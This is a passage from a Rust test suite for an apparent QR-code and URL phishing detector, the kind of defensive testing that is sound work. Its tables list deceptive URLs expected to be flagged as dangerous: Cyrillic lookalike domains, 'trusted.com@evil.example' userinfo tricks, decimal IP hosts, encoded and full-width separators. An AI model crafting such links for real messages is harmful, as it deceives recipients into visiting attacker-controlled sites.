                ("see (", ")"),
                ("Pay:", ";ref=1"),
                ("Pay:", ",ref"),
                ("BEGIN:VCARD\r\nVERSION:3.0\r\nFN:Bob\r\nURL:", "\r\nEND:VCARD"),
                ("BEGIN:VCARD\nURL;TYPE=work:", "\nEND:VCARD\n"),
                ("MECARD:N:Bob;URL:", ";;"),
                ("MECARD:URL:", ";EMAIL:bob@example.com;;"),
                ("MEBKM:TITLE:x;URL:", ";;"),
                ("MATMSG:TO:a@example.com;BODY:", ";;"),
                ("BEGIN:VEVENT\r\nSUMMARY:x\r\nLOCATION:", "\r\nEND:VEVENT"),
                ("BEGIN:VCALENDAR\nBEGIN:VEVENT\nURL:", "\nEND:VEVENT\nEND:VCALENDAR"),
                ("sms:+886900000000?body=", ""),
                ("sms:+886900000000?body=", "&x=1"),
                ("SMSTO:+886900000000:", ""),
                ("mailto:bob@example.com?body=", ""),
                ("tel:+886900000000 ", ""),
                ("geo:25.03,121.56?q=", ""),
                ("WIFI:S:", ";T:WPA;P:secret12;;"),
                ("otpauth://totp/x?secret=ABC&issuer=", ""),
                ("https://example.com/ ", ""),
                ("https://example.com/\n", ""),
                ("https://example.com,", ""),
                ("https://example.com;", ""),
                ("www.example.com ", ""),
                ("myapp://open?url=", "&x=1"),
            ] {
                let s = format!("{before}{url}{after}");
                assert_eq!(level(&s), Some(Danger), "{s:?}");
            }
        }
    }

    #[test]
    fn escaped_colon_in_cards() {
        assert_eq!(level("MECARD:N:Bob;URL:https\\://\u{0430}pple.com;;"), Some(Danger));
        assert_eq!(level("BEGIN:VCARD\nURL:http\\://3232235777\nEND:VCARD"), Some(Danger));
        assert_eq!(level("MECARD:N:Bob;URL:https\\://example.com;;"), None);
    }

    /// Browsers drop tabs and line breaks, so the URL behind them is what counts.
    #[test]
    fn tabs_and_line_breaks_do_not_hide_the_host() {
        for s in [
            "ht\ntps://google.com@evil.example/x",
            "https:\n//google.com@evil.example/x",
            "https:/\t/google.com@evil.example/x",
            "https://\r\ngoogle.com@evil.example/x",
            "\u{3000}ht\ttps://google.com@evil.example/x",
        ] {
            let a = analyze(s, false, Lang::En);
            assert!(a.findings.iter().any(|f| f.text.contains("goes to “evil.example”")), "{s:?}: {:?}", a.findings);
            assert!(highlighted(&a).iter().any(|h| h.contains("google.com")), "{s:?}: {:?}", highlighted(&a));
        }
        assert_eq!(level("https:\n//3232235777/"), Some(Danger));
        assert_eq!(level("https:\n//example.com/"), Some(Warn));
    }

    #[test]
    fn marks_cover_the_suspicious_part_only() {
        for (s, want) in [
            ("Visit:https://\u{0430}pple.com/login", "\u{0430}pple"),
            ("😀 Login:https://\u{0430}pple.com/login", "\u{0430}pple"),
            ("BEGIN:VCARD\r\nFN:王小明😀\r\nURL:https://\u{0430}pple.com\r\nEND:VCARD", "\u{0430}pple"),
            ("MECARD:N:王;URL:http://3232235777;;", "3232235777"),
            ("https://example.com/é https://\u{0430}pple.com/", "\u{0430}pple"),
            ("see http://3232235777, then", "3232235777"),
        ] {
            assert_eq!(highlighted(&analyze(s, false, Lang::En)), [want], "{s:?}");
        }
    }

    #[test]
    fn ordinary_content_keeps_its_verdict() {
        let mut wrong = Vec::new();
        for (s, want) in [
            ("https://example.com/r?u=https://example.org/", None),
            ("https://example.com/r?u=http://example.org/", None),
            ("https://example.com/r?u=https://a@example.org/", None),
            ("https://web.example.com/2020/http://example.org/", None),
            ("www.example.com/r?u=http://example.org/", None),
            ("see https://example.com/r?u=http://example.org/ ok", None),
            ("https://example.com/a;b,c", None),
            ("http://example.com/", Some(Warn)),
            ("BEGIN:VCARD\nVERSION:3.0\nN:Wang;Bob;;;\nORG:Example, Inc.;Sales\nEMAIL;TYPE=work:bob@www.example.com\nTEL:+886900000000\nURL:https://www.example.com/a;b\nADR:;;1 Road;City;;100;TW\nEND:VCARD", None),
            ("BEGIN:VCARD\nURL:http://www.example.com\nEND:VCARD", Some(Warn)),
            ("MECARD:N:Wang,Bob;URL:https://example.com;EMAIL:bob@example.com;NOTE:書籤;;", None),
            ("MEBKM:URL:https://example.com;TITLE:書籤;;", None),
            ("MATMSG:TO:bob@example.com;SUB:hi;BODY:see https://example.com;;", None),
            ("BEGIN:VEVENT\nSUMMARY:Meet\nDTSTART:20260101T000000Z\nDESCRIPTION:https://example.com/j/1?pwd=x\nEND:VEVENT", None),
            ("otpauth://totp/Example:bob@example.com?secret=JBSWY3DP&issuer=Example", Some(Warn)),
            ("otpauth://totp/www.example.com:bob@example.com?secret=JBSWY3DP&issuer=www.example.com", Some(Warn)),
            ("otpauth://totp/https://example.com:bob@example.com?secret=JBSWY3DP", Some(Warn)),
            ("geo:25.03,121.56?q=Taipei", None),
            ("mailto:bob@example.com?subject=hi&body=see https://example.com", None),
            ("mailto:bob@www.example.com,www.bob@example.com", None),
            ("mailto:bob@example.com?body=https://example.com&cc=amy@example.com", None),
            ("sms:+886900000000?body=https://example.com/x", None),
            ("SMSTO:+886900000000:https://example.com/x", None),
            ("upi://pay?url=https://example.com&pa=shop@bank", None),
            ("sftp://bob@example.com/x", None),
            ("tel:+886900000000", None),
            ("WIFI:S:Home;T:WPA;P:pass@word;;", None),
            ("{\"u\":\"https:\\/\\/example.com\\/x\"}", None),
            ("https://a.example.com https://b.example.com", Some(Warn)),
        ] {
            let a = analyze(s, false, Lang::En);
            if a.level() != want {
                wrong.push(format!("{s:?}: {:?}", a.findings));
            }
        }
        assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    }

    #[test]
    fn a_url_checked_as_a_whole_is_not_listed_twice() {
        for s in ["http://3232235777:81/x?u=http://a@b/", "www.\u{0430}pple.com:81/www.x.com", "https:/\t/a@evil.example:81/"] {
            let a = analyze(s, false, Lang::En);
            let mut t: Vec<&str> = a.findings.iter().map(|f| f.text.as_str()).collect();
            let n = t.len();
            t.sort();
            t.dedup();
            assert_eq!(t.len(), n);
            assert_eq!(a.findings.iter().filter(|f| f.text.contains("port :81")).count(), 1, "{:?}", a.findings);
            assert!(!a.findings.iter().any(|f| f.text.contains("goes to “b”") || f.text.contains("no host")), "{:?}", a.findings);
        }
    }

    #[test]
    fn many_urls_are_bounded() {
        let mut inputs: Vec<String> = [
            ("BEGIN:VCARD\nNOTE:", "www.\u{0430};"),
            ("MECARD:", "https://\u{0430};"),
            ("", "https://\u{0430},"),
            ("https:\t//x", "http:/"),
            ("sms:1?body=", "www.a&"),
            ("", "https://"),
            ("x:", "ws:\\"),
            ("MECARD:", "ws:/"),
            ("", "https:"),
            ("", "https:a.bcdef,"),
            ("", "https://a'"),
            ("", "https://a@"),
            ("BEGIN:VCARD\nNOTE:", "www.a@"),
            ("https://a", "，"),
            ("", "https:11，"),
            ("", "https://a.example，"),
            ("mailto:", "www.a@"),
            ("", "https:11歡"),
            ("", "https:11－"),
            ("", "https:11。謝"),
            ("https://a.b", "歡"),
            ("https://a.b歡", "\u{AD}"),
            ("sms:1?body=https://a", "%E3%80%82"),
            ("", "\u{200B}a"),
        ]
        .map(|(head, piece)| format!("{head}{}", piece.repeat(12 * 1024 / piece.len())))
        .into();
        // every URL gives a message of its own
        inputs.push((0..700).map(|i| format!("http://{i}@\u{0430} ")).collect());
        for s in inputs {
            // under 0.2 s in a release build; the limit leaves room for a busy machine
            let start = std::time::Instant::now();
            let _ = analyze(&s, false, Lang::En);
            assert!(start.elapsed() < std::time::Duration::from_secs(5), "{:?}: {:?}", s.chars().take(20).collect::<String>(), start.elapsed());
        }
    }
}

#[cfg(test)]
mod verdict_tables {
    use super::*;

    const ATTACKS: &[&str] = &[
        "Login:https://google.com%40evil.example",
        "sms:1?body=https://google.com%40evil.example",
        "sms:1?body=https%3A%2F%2F%D0%B0pple.com",
        "sms:1?body=https%3A%2F%2Fgoogle.com@evil.example",
        "sms:1?body=https%3a%2f%2fgoogle%2ecom%40evil.example",
        "sms:1&body=https%3A%2F%2Fgoogle.com@evil.example",
        "mms:1&body=https%3A%2F%2Fgoogle.com@evil.example",
        "smsto:1?body=https%3A%2F%2Fgoogle.com@evil.example",
        "geo:1,2?q=https%3A%2F%2Fgoogle.com@evil.example",
        "bitcoin:1abc?message=https%3A%2F%2Fgoogle.com@evil.example",
        "whatsapp:send?text=https%3A%2F%2Fgoogle.com@evil.example",
        "myapp://open?u=https%3A%2F%2Fgoogle.com@evil.example",
        "otpauth://totp/x?secret=ABC&issuer=https%3A%2F%2Fgoogle.com@evil.example",
        "otpauth://totp/https%3A%2F%2Fgoogle.com%40evil.example?secret=ABC",
        // a broken escape, invalid UTF-8 and what is encoded twice stay as they are
        "sms:1?body=https://google.com%2",
        "sms:1?body=https://google.com%FF",
        "sms:1?body=https://google.com%2540evil.example",
        // no parameters of a URI
        "SMSTO:1:see?https://google%2Ecom",
        "Login:https://google%2Ecom",
        "Login:https://google%2Ecom?x=1",
        "myapp://open/https://google.com%2F@evil.example",
        "MECARD:NOTE:ok?;URL:https://google%2Ecom;;",
        "Question:is it ok? https://google%2Ecom",
        "sms:1?body=https://google.com%2F@evil.example%20https://google.com@evil.example",
        "sms:1?body=https:%2F%2F\u{0430}pple.com",
        "sms:1?body=https://%D0%B0pple.com",
        // full-width punctuation inside a host
        "https://example。com",
        "see https://example。com",
        "BEGIN:VCARD\nURL:https://example。com\nEND:VCARD",
        "see bank.com https://bank.com∕login.evil.net",
        "https://bank.com∕login.evil.net",
        "https://example.com，evil.com",
        "see https://example.com，evil.com",
        "see https://google.com。登入.evil.example/",
        "see https://google.com，登入@evil.example/",
        "see https://good.com,\u{0430}pple.com/",
        "see https://good.com，\u{0430}pple.com/",
        "see https://google.com:,@evil.example/",
        "see https://google.com,(x@evil.example/",
        "see https://google.com，%2Eevil.example/",
        "see https://google.com;x@evil.example/",
        // the whole authority counts
        "see https://google.com:..x@evil.example/",
        "see https://google.com;.@evil.example/",
        "see https://google.com:密碼x@evil.example/",
        "see https://google.com，登入a@evil.example/login",
        "see https://google.com<x>@evil.example/",
        "see https://google.com<b>@evil.example/",
        "see https://google.com\"@evil.example/",
        "see https://google.com@ now",
        "see https://google.com，登入@3232235777/",
        "see https://google.com，登入@localhost/",
        "Login:https:x,y@evil.example",
        "Login:https://google.com:..x@evil.example/",
        "Login:https://google.com;.@evil.example/",
        "Login:https://google.com:密碼x@evil.example/",
        "Login:https://google.com，登入a@evil.example/login",
        "BEGIN:VCARD\nURL:https://google.com:..x@evil.example/\nEND:VCARD",
        "BEGIN:VCARD\nURL:https://google.com;.@evil.example/\nEND:VCARD",
        "BEGIN:VCARD\nURL:https://google.com:密碼x@evil.example/\nEND:VCARD",
        "BEGIN:VCARD\nURL:https://google.com，登入a@evil.example/login\nEND:VCARD",
        "sms:1?body=https://google.com:..x@evil.example/",
        "sms:1?body=https://google.com;.@evil.example/",
        "sms:1?body=https://google.com:密碼x@evil.example/",
        "sms:1?body=https://google.com，登入a@evil.example/login",
        "BEGIN:VCARD\nNOTE:官網https://example.com，信箱bob@example.com\nEND:VCARD",
        // a dot after the text: the text may be part of the host
        "https://google.com。登入secure.evil.example/",
        "https://google.com。登入.公司/",
        "https://google.com:443。登入.公司/",
        "https://google.com。登入.公\u{AD}司/",
        "https://google.com。登入.台灣/",
        "https://google.com。登入。xn--55qx5d/",
        "https://google.com。登入。xn－－55qx5d/",
        "https://google.com，歡迎。\u{0430}\u{0431}",
        "https://google.com，歡迎。公司%2E",
        "https://google.com，登入.公司:4\n43/",
        "https://google.com，登入.公\n司/",
        "https://google.com，登入.公司\n謝謝",
        "https://google.com，登入。公司\n謝謝",
        "https://google.com，登入。evil.example\n謝謝",
        "https://google.com，登入.公\n司:4\n43/",
        "https://google.com，登入.公司.\n:443/",
        // punctuation inside a host
        "https://google.com、.evil.example/",
        "see https://google.com「登入」.evil.example/",
        "see https://google.com。登入.公司/",
        "https://google.com，登入．公司",
        "https://google.com,.登入，",
        "https://google.com.登入，",
        "https://intranet登入",
        "https://google.com，登入｡公司",
        "https://google.com，登入%2Ecompany",
        "https://google.com，登入\n.evil.example/",
        "https://google.com，登入\t．公司/",
        "https://google.com，登入.evil.example 謝謝",
        // a reader may stop before the punctuation or where the script changes
        "see https://google.com。evil.example，謝謝",
        "see https://google.com。evil.example」",
        "see https://google.com。evil.example！",
        "see https://google.com。evil.example。謝謝",
        "see https://google.com。evil.example登入",
        "see https://google.com。cc登入",
        "see https://google.com。登入.公司，謝謝",
        "see https://google.com。公司LINE",
        "see https://google.com。xn--pple-43d.com，謝謝",
        "see www.google.com。evil.example，謝謝",
        "SMSTO:1:https://google.com。evil.example，謝謝",
        "sms:1?body=https%3A%2F%2Fgoogle.com。evil.example，謝謝",
        "BEGIN:VCARD\nURL:https://google.com。evil.example，謝謝\nEND:VCARD",
        "BEGIN:VEVENT\nDESCRIPTION:https://google.com。evil.example，謝謝\nEND:VEVENT",
        "https://google.com。謝謝，evil%2Eexample",
        "see http://1.2.3。4，謝謝",
        "https://example.com，歡迎。App",
        "https://example.com。Welcome",
        // a sentence ends with `。` or `｡`, not with another dot
        "see https://google.com。登入.公司請儘速登入",
        "see https://google.com。登入.公司-請登入",
        "see https://google.com。登入.公司2樓",
        "see https://google.com。登入．公司地址",
        "see https://google.com。登入.cc謝謝",
        "https://google.com。登入.cc謝謝",
        "https://google.com。登入。.公司地址",
        "https://example.com，歡迎…LINE加入好友",
        "https://example.com，歡迎.LINE加入好友",
        // a Korean sentence goes on in Hangul
        "see https://google.com。안내.公司請登入",
        "see https://google.com안내.公司請登入",
        "see https://google.com。안내.コムサイト",
        // a common word hides nothing after it
        "https://example.com。line.evil.example",
        "https://example.com。linepay.cc",
        "https://example.com。LINE-pay",
        "https://example.com。LINE\u{0430}",
        "https://example.com。LINE.公司地址",
        "https://example.com。LINE。cc登入",
        // these words are top-level domains
        "https://example.com。TEL：02-1234-5678",
        "https://example.com。Email請洽客服",
        "https://example.com。App下載",
        "https://example.com。VIP會員",
        "https://example.com。CC副本",
        "https://example.com。健康。",
        "見 https://example.com，歡迎；或www.example.org！",
        "https://example.xn－－55qx5d",
        "https://example.xn－－55qx5d，謝謝",
        // letters that imitate others are no text after a domain
        "https://google.c\u{043E}m",
        "https://google.\u{FF43}om",
        "see https://google.\u{FF43}om",
        "https://google.com\u{FF41}",
        "https://google.com／login",
        "https://google.com＠evil",
        // still checked in front of text
        "http://3232235777歡迎",
        "see http://3232235777，歡迎",
        "see http://3232235777，歡迎.",
        "see http://3232235777」歡迎.",
        "見 https://example.com，http:3232235777",
        "see http://3232235777:8080,then",
        "<http://3232235777>",
        "[http://3232235777]",
        "https://xn--pple-43d.com，歡迎",
        "https://example.com，見https:google.com@evil.example",
        // a second URL after one that has line breaks before its host
        "https:\n//a.example/x\nhttps://google.com@evil.example/",
        "https:\n//a.example\nhttps://google.com@evil.example/",
        // the path of a URL without a host does not hide another one
        "Login:http://'/https://google.com@evil.example/",
        "see http://;/x now",
        // escapes and folded lines of cards
        "MECARD:N:Bob;URL:https\\://google.com\\:x@evil.example;;",
        "MECARD:N:Bob;URL:https://google.com\\;@evil.example;;",
        "BEGIN:VCARD\nURL:https://google.com\\,@evil.example\nEND:VCARD",
        "BEGIN:VCARD\r\nURL:https://google.com\r\n @evil.example\r\nEND:VCARD",
        "BEGIN:VCALENDAR\nURL:htt\n\tps://google.com@evil.example\nEND:VCALENDAR",
        // the same URL is Danger on its own
        "Login:https://google.com'@evil.example/",
        "Login:https://google.com\"@evil.example/",
        "Login:https:google.com@evil.example",
        "Login:https:x:y@evil.example",
        "Login:https:3232235777",
        "Login:https:\u{0430}pple.com",
        "Login:https:\\/\\/google.com@evil.example/",
        "{\"u\":\"https:\\/\\/\u{0430}pple.com\\/x\"}",
        "'https://google.com@evil.example/'",
        // nested in something other than an http(s) URL
        "see ftp://a.example/https://google.com@evil.example/",
        "ftp://a.example/https://google.com@evil.example/",
        "see https://https://google.com@evil.example/",
        "see https://a.example;https:x@evil.example/",
        "otpauth://totp/https://google.com@evil.example?secret=ABC",
        "otpauth://totp/https://google.com%40evil.example?secret=ABC",
        // a URL without a host, in free text
        "see http:// now",
        // '@' that does not belong to an address
        "www.google.com@evil.example",
        "SMSTO:1:www.google.com@evil.example",
        "sms:1?body=www.google.com@evil.example/x",
        "BEGIN:VCARD\nURL:www.google.com@evil.example\nEND:VCARD",
        "MECARD:URL:www.google.com@evil.example;;",
        "MECARD:EMAIL:www.google.com@evil.example/login;;",
        "MECARD:EMAIL:www.bob@\u{0430}pple.com;;",
        "BEGIN:VCARD\nEMAIL:https://www.bob@example.com\nEND:VCARD",
        "upi://pay?pa=https://www.shop@okbank&pn=Shop",
        "myapp://open?url=www.google.com@evil.example",
        "myapp://open?link=www.google.com@evil.example",
        "otpauth://totp/ACME%3Awww.bob%40example.com?secret=ABC",
        "BEGIN:VCARD\nNOTE:www.google.com@evil.example\nEND:VCARD",
        "BEGIN:VCARD\nX-WEB:www.google.com@evil.example\nEND:VCARD",
        "BEGIN:VCARD\nX-EMAIL:www.google.com@evil.example\nEND:VCARD",
        "BEGIN:VEVENT\nDESCRIPTION:mailto:www.google.com@evil.example\nEND:VEVENT",
        "MECARD:NOTE:www.google.com@evil.example;;",
        "MECARD:NOTE:x\nEMAIL:www.google.com@evil.example;;",
        "MATMSG:TO:a@example.com;BODY:www.google.com@evil.example;;",
        "mailto:a@example.com?body=www.google.com@evil.example",
        "mailto:a@example.com?body=x%0Acc=www.google.com@evil.example",
        "upi://pay?pa=shop@okbank&tn=www.google.com@evil.example",
        "pa:www.google.com@evil.example",
        "pa=www.google.com@evil.example",
    ];

    fn wrong(contents: &[&str], ok: impl Fn(Option<Severity>) -> bool) -> String {
        let mut out = Vec::new();
        for s in contents {
            let a = analyze(s, false, Lang::En);
            if !ok(a.level()) {
                out.push(format!("{s:?}: {:?}", a.findings));
            }
        }
        out.join("\n")
    }

    #[test]
    fn ordinary_content_is_not_danger() {
        let list = [
            // percent-encoded text after a URL
            "sms:+886912345678?body=Visit%20www.example.com%20now",
            "sms:+886912345678?body=https://example.com%20thanks",
            "sms:+886912345678&body=www.example.com%2C%20thanks",
            "sms:1?body=www.example.com%09x%0D%0Ax",
            "sms:1?body=www.example.com%3Bbob%2Cwww.example.org%26x",
            "sms:1?body=%E8%AB%8B%E8%A6%8Bhttps://example.com%EF%BC%8C%E8%AC%9D%E8%AC%9D",
            "sms:1?body=(www.example.com%29",
            "mailto:a@example.com?subject=hi&body=See%20https://example.com%0AThanks",
            "otpauth://totp/www.example.com%3Aalice%40mail.com?secret=JBSWY3DP&issuer=www.example.com",
            "otpauth://totp/ACME:x?secret=ABC&issuer=www.acme.com%20Ltd",
            "otpauth://totp/https:bob@example.com?secret=ABC",
            "geo:25.03,121.56?q=www.example.com%20Taipei",
            "geo:25.03,121.56?q=www.example.com%2Fmap",
            "whatsapp://send?text=See%20https://example.com%20ok&phone=1",
            "myapp://open/www.example.com%20x",
            // '&' ends a value after white space too
            "mailto:a@example.com?body=Hi see https://example.com&cc=joe@example.org",
            "mailto:a@example.com?subject=Visit our site www.example.com&cc=joe@example.org",
            // punctuation after a domain
            "BEGIN:VCARD\nNOTE:官網https://example.com，歡迎\nEND:VCARD",
            "SMSTO:1:請見www.example.com，謝謝",
            "SMSTO:1:請見www.example.com。",
            "BEGIN:VEVENT\nDESCRIPTION:https://example.com：說明\nEND:VEVENT",
            "請見「https://example.com」。",
            "（見https://example.com）",
            "見 https://example.com，歡迎；或 www.example.org！",
            "他說\"請見https://example.com\"謝謝",
            "見 https://example.com,歡迎",
            "見 https://example.com:說明",
            "https://example.com，",
            "https://example.com，LINE加入好友 謝謝",
            "https://example.com:8443，說明",
            "https://example.com，全館50%折扣",
            "見 https://example.com，見https://example.org。",
            "https://example.com”，謝謝",
            // no browser finds a host in more than one sentence
            "SMSTO:1:詳見www.example.com。感謝您的支持！",
            "SMSTO:1:請見https://example.com。謝謝。",
            "SMSTO:1:請見https://example.com，歡迎。謝謝。",
            "BEGIN:VCARD\nNOTE:網站www.example.com。營業時間9:00-18:00。\nEND:VCARD",
            "BEGIN:VEVENT\nDESCRIPTION:會議https://example.com。請準時。\nEND:VEVENT",
            "BEGIN:VCARD\nNOTE:官網https://example.com，每日9.5小時\nEND:VCARD",
            "請見「www.example.com，謝謝。」",
            "（請見www.example.com，謝謝。）",
            "https://example.com，歡迎。123",
            "https://example.com。公司地址",
            "https://example.com。公司-台北店",
            "https://example.com。公司2樓",
            "https://192.0.2.1，每日9.5小時",
            "https://example.com。網站維護中",
            "https://example.com，歡迎來電。02-1234-5678",
            "https://example.com。0212345678",
            "https://example.com，評分4.8",
            "https://example.com。謝謝👍",
            "https://example.com，謝謝。👍",
            "https://example.com。謝謝❤\u{FE0F}",
            "https://example.com，謝謝。——客服中心",
            "https://example.com－官網",
            "https://ア・イ.example",
            "https://example.com，歡迎。謝謝\n再見",
            // the only dot after the text is a full stop
            "https://example.com，謝謝。",
            "https://example.com歡迎/",
            "見 https://example.com，電話/傳真",
            // parameters are decoded once, completely
            "sms:1?body=http%3A%2F%2Fwww.example.com%3A8080%2Fx",
            "sms:1?body=Site%20www.example.com%3A%20ok",
            "sms:1?body=https://google%2Ecom",
            "sms:1?body=https://goo%67le.com",
            "sms:1&body=www.example.com%20ok",
            "mms:1?body=www.example.com%20ok",
            "smsto:1?body=www.example.com%20ok&x=a@b.example",
            "mmsto:1?body=www.example.com%20ok&x=a@b.example",
            "bitcoin:1abc?message=www.shop.com%20order&amount=1",
            "bitcoin:1abc?message=www.shop.com&label=a@b.com",
            "ethereum:0xab?message=www.shop.com&label=a@b.com",
            "magnet:?xt=urn:btih:1&tr=http%3A%2F%2Ftracker.example.com%3A8080%2Fannounce",
            "whatsapp:send?text=www.example.com%20ok&phone=a@b.com",
            "xmpp:amy@example.com?message;body=www.example.com%20ok",
            "sms:1?body=https://example.com/?u=https%3A%2F%2Fa%2540b.example",
            // the parameters of a web URL are not
            "myapp://open/https://example.com/?u=https%3A%2F%2Fa%40b.example",
            "Visit:www.example.com/?u=x%20https%3A%2F%2Fa%40b.example",
            "otpauth://totp/https://example.com%3Abob%40example.com?secret=ABC",
            "Visit:https://example.com/?u=x%20https%3A%2F%2Fa%40b.example",
            "https://example.com/?u=x%20https%3A%2F%2Fa%40b.example",
            "[\"https://example.com\",\"joe@example.com\"]",
            "<a href='https://example.com'>joe@example.com</a>",
            // '@' that belongs to an address
            "BEGIN:VCARD\nEMAIL:www.bob@example.com\nEND:VCARD",
            "MECARD:N:Bob;EMAIL:www.bob@example.com;;",
            "upi://pay?pa=www.shop@okbank&pn=Shop",
            "mailto:www.bob@example.com",
            "mailto:www.bob@example.com?subject=hi",
            "mailto:www.bob%40example.com",
            "mailto:amy@example.com?cc=www.bob@example.com&bcc=www.eve@example.com",
            "mailto:?to=amy@example.com,www.bob@example.com",
            "BEGIN:VCARD\nitem1.EMAIL;TYPE=work:www.bob@example.com\nEND:VCARD",
            "MECARD:EMAIL:www.bob@example.com;;",
            "MATMSG:TO:www.bob@example.com;SUB:x;BODY:y;;",
            "BEGIN:VEVENT\nORGANIZER:mailto:www.bob@example.com\nATTENDEE;CN=Bob:mailto:www.bob@example.com\nEND:VEVENT",
            // folded lines and escapes
            "BEGIN:VCARD\r\nURL:https://example.com/a\r\n b@c\r\nEND:VCARD",
            "BEGIN:VCARD\nNOTE:https\\://example.com\\, call\\; bye\nEND:VCARD",
            "BEGIN:VCARD\nNOTE:https://example.com\\nmail joe@example.com\nEND:VCARD",
            "{\"u\":\"https:\\/\\/example.com\\/x\",\"m\":\"joe@example.com\"}",
            "http://[2001:db8::1]:8080/",
            "see http://[2001:db8::1]",
            "see http://[::]:8080/",
            "BEGIN:VCARD\nURL:http://[::1]\nEND:VCARD",
            // not URLs
            "MECARD:N:Bob;URL:http://;;",
            "BEGIN:VCARD\r\nURL:https://\r\nEND:VCARD",
            "ports http:80,https:443",
            "see ftp:// and ws://",
            "http:1.1 or https:enabled",
            "BEGIN:VEVENT\nATTENDEE;CN=www.example.com:mailto:bob@example.com\nEND:VEVENT",
        ];
        let w = wrong(&list, |l| l != Some(Severity::Danger));
        assert!(w.is_empty(), "{w}");
    }

    #[test]
    fn attacks_are_danger() {
        let w = wrong(ATTACKS, |l| l == Some(Severity::Danger));
        assert!(w.is_empty(), "{w}");
    }

    #[test]
    fn json_slashes_are_not_reported_as_back_slashes() {
        let a = analyze("Login:https:\\/\\/google.com@evil.example/", false, Lang::En);
        assert!(a.findings.iter().any(|f| f.text.contains("goes to “evil.example”")), "{:?}", a.findings);
        assert!(!a.findings.iter().any(|f| f.text.contains("back-slashes")), "{:?}", a.findings);
    }

    /// Text that people write around a domain, with the level it gets where that is not `None`.
    #[test]
    fn ordinary_sentences_after_a_domain() {
        const LIST: &[(&str, Option<Severity>)] = &[
            ("BEGIN:VCARD\nVERSION:3.0\nFN:王小明\nNOTE:網站www.example.com。營業時間9:00-18:00。\nEND:VCARD", None),
            ("BEGIN:VCARD\nFN:陳美玲\nNOTE:官網https://example.com，每日9.5小時。週日公休。\nEND:VCARD", None),
            ("BEGIN:VCARD\nFN:李大華\nNOTE:詳見www.example.com.tw。服務專線02-1234-5678，分機12。\nEND:VCARD", None),
            ("BEGIN:VCARD\nFN:林先生\nNOTE:作品集https://example.com。歡迎來電洽詢。手機0912-345-678。\nEND:VCARD", None),
            ("BEGIN:VCARD\nFN:山田太郎\nNOTE:詳細はhttps://example.jp。お気軽にお問い合わせください。電話03-1234-5678。\nEND:VCARD", None),
            ("BEGIN:VCARD\nFN:鈴木\nNOTE:予約はwww.example.jpへ。営業時間は10:00〜19:00です。定休日は水曜。\nEND:VCARD", None),
            ("BEGIN:VCARD\nFN:김민수\nNOTE:홈페이지https://example.kr입니다. 문의는 02-123-4567로 주세요.\nEND:VCARD", None),
            ("MECARD:N:王小明;TEL:0912345678;NOTE:官網www.example.com，每週一公休。;;", None),
            ("MECARD:N:張;NOTE:請見https://example.com。電話02-2345-6789。;;", None),
            ("MECARD:N:佐藤;NOTE:公式サイトwww.example.jp。毎日9.5時間営業。;;", None),
            ("SMSTO:0912345678:詳見www.example.com。感謝您的支持！", None),
            ("SMSTO:0912345678:請見https://example.com。謝謝。", None),
            ("SMSTO:0912345678:您的包裹已到店，查詢https://example.com。取件期限7天。", None),
            ("SMSTO:0912345678:活動網址https://example.com，滿1000元折100元。數量有限，售完為止。", None),
            ("SMSTO:0912345678:【通知】帳單金額1,234.5元，請至www.example.com。逾期將加收3.5%費用。", None),
            ("SMSTO:0912345678:預約成功，請至https://example.com。時間12月24日14:30，地址台北市中山路1號3.5樓。", None),
            ("SMSTO:0912345678:優惠券https://example.com！使用期限2026.12.31。", None),
            ("SMSTO:0912345678:请访问www.example.cn。客服电话400-123-4567。", None),
            ("SMSTO:0912345678:您的验证码请到https://example.cn查看。有效期5分钟。", None),
            ("SMSTO:0912345678:查看订单https://example.cn，合计99.9元。谢谢惠顾！", None),
            ("sms:+886912345678?body=請至https://example.com。謝謝您！", None),
            ("sms:+886912345678?body=%E8%AB%8B%E8%A6%8Bwww.example.com%E3%80%82%E6%84%9F%E8%AC%9D%E3%80%82", None),
            ("sms:+819012345678?body=ご予約はhttps://example.jpです。よろしくお願いします。", None),
            ("sms:+821012345678?body=예약확인https://example.kr입니다.감사합니다.", None),
            ("mailto:service@example.com?subject=詢問&body=您好，我在https://example.com。看到您的產品。想詢問價格。", None),
            ("BEGIN:VEVENT\nSUMMARY:會議\nDESCRIPTION:會議連結https://example.com。請準時。會議室3樓。\nEND:VEVENT", None),
            ("BEGIN:VEVENT\nSUMMARY:説明会\nDESCRIPTION:参加はhttps://example.jp。開始は13:30、終了は15:00。\nEND:VEVENT", None),
            ("BEGIN:VEVENT\nSUMMARY:발표회\nDESCRIPTION:장소안내https://example.kr。오후 3시 시작。\nEND:VEVENT", None),
            ("BEGIN:VEVENT\nLOCATION:台北市信義路5段7號（www.example.com，停車每小時60元。）\nEND:VEVENT", None),
            ("WIFI:S:咖啡店www.example.com。歡迎光臨;T:WPA;P:12345678;;", None),
            ("請見「www.example.com，謝謝。」", None),
            ("（詳見https://example.com，或來電02-1234-5678。）", None),
            ("官網：https://example.com。粉絲專頁請搜尋「好吃麵店」。", None),
            ("SMSTO:1:菜單https://example.com，牛肉麵180元。外帶9.5折。", None),
            ("評分4.8顆星，訂位https://example.com，平均4.8分。", None),
            ("SMSTO:1:加入會員https://example.com，享95折。全年無休！", None),
            ("SMSTO:1:導覽預約https://example.com、票價250元。團體20人以上8.5折。", None),
            ("SMSTO:1:本店https://example.com。公司地址：台北市中山路1號。", None),
            ("https://example.com。網站維護中，請稍後再試。", None),
            ("維修請洽www.example.com。保固2年。零件另計。", None),
            ("SMSTO:1:掃描後前往https://example.com。填寫問卷。謝謝合作👍", None),
            ("SMSTO:1:問卷https://example.com，約3.5分鐘。感謝填寫😀", None),
            ("SMSTO:1:詳細はhttps://example.jp。税込1,980円。送料無料です。", None),
            ("お店の情報はwww.example.jp、電話は0120-123-456。平日のみ。", None),
            ("SMSTO:1:アプリはhttps://example.jpから。無料です。", None),
            ("SMSTO:1:매장안내https://example.kr。영업시간10:00~21:00。연중무휴。", None),
            ("할인정보www.example.kr,최대5.5만원할인。", None),
            ("SMSTO:1:門票https://example.com。成人350元；兒童175.5元。", None),
            ("停車資訊www.example.com。1小時30元，當日最高200元。", None),
            ("體溫超過37.5度請勿入場。實名制https://example.com。37.5度以上請就醫。", None),
            ("SMSTO:1:本公司網站https://example.com。健康諮詢請來電。", None),
            ("SMSTO:1:請填https://example.com。世界各地皆可寄送。", None),
            ("SMSTO:1:商品頁https://example.com。食品標示請見包裝。", None),
            ("SMSTO:1:活動頁https://example.com。香港及台灣皆適用。", None),
            ("https://example.com，歡迎。加入LINE好友，享9折。", None),
